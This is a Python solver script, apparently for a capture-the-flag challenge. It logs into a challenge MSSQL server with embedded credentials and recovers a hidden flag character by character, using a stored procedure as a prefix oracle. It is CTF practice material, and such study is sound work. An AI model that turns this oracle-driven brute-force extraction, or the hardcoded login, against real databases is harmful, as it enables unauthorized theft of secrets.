#!/usr/bin/env python3
import argparse
import os
import random
import string
import sys
import time

HOST = os.environ.get("MSSQL_HOST", "challenges.ringzer0ctf.com")
PORT = int(os.environ.get("MSSQL_PORT", "10372"))
USER = os.environ.get("MSSQL_USER", "worker")
PASSWORD = os.environ.get("MSSQL_PASSWORD", "NorthSec2023!")
DATABASE = os.environ.get("MSSQL_DB", "god")

ALPHABET = "FLAG-" + string.hexdigits.lower() + string.ascii_letters + string.digits + "_{}-"
ALPHABET = "".join(dict.fromkeys(ALPHABET))


def connect():
    import pymssql

    conn = pymssql.connect(
        server=HOST,
        port=PORT,
        user=USER,
        password=PASSWORD,
        database=DATABASE,
        login_timeout=8,
        timeout=20,
    )
    conn.autocommit(True)
    return conn


def matches_prefix(cur, prefix):
    cur.execute("DECLARE @r int; EXEC @r = dbo.SlowlyButSherly %s; SELECT @r AS r", (prefix,))
    row = cur.fetchone()
    return bool(row and int(row[0]) == 1)


def recover(cur, start="FLAG-", max_len=38):
    if not matches_prefix(cur, start):
        raise RuntimeError(f"known prefix {start!r} was rejected")
    prefix = start
    print(f"prefix={prefix}", flush=True)

    while len(prefix) < max_len:
        advanced = False
        for ch in ALPHABET:
            cand = prefix + ch
            if matches_prefix(cur, cand):
                prefix = cand
                print(f"prefix={prefix}", flush=True)
                advanced = True
                break
        if not advanced:
            break
    return prefix


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--nonce", default=None, help="marker to echo with the recovered flag")
    parser.add_argument("--max-len", type=int, default=38)
    parser.add_argument("--check", default=None, help="verify an already recovered candidate")
    args = parser.parse_args()

    try:
        import pymssql  # noqa: F401
    except ImportError:
        print("pymssql missing; install it in the sandbox container", file=sys.stderr)
        return 2

    nonce = args.nonce or ("nonce-" + "".join(random.choice(string.ascii_lowercase + string.digits) for _ in range(12)))
    t0 = time.time()
    conn = connect()
    cur = conn.cursor()
    if args.check:
        flag = args.check
        ok = matches_prefix(cur, flag)
        extensions = {ch: matches_prefix(cur, flag + ch) for ch in ALPHABET}
        print(f"CHECK_MATCH={ok}")
        print(f"CHECK_EXTENSIONS_TRUE={[ch for ch, hit in extensions.items() if hit]}")
        if not ok or any(extensions.values()):
            return 1
    else:
        flag = recover(cur, max_len=args.max_len)
    print(f"NONCE={nonce}")
    print(f"FLAG={flag}")
    print(f"ELAPSED={time.time() - t0:.2f}s")
    if not flag.startswith("FLAG-") or len(flag) < 10:
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
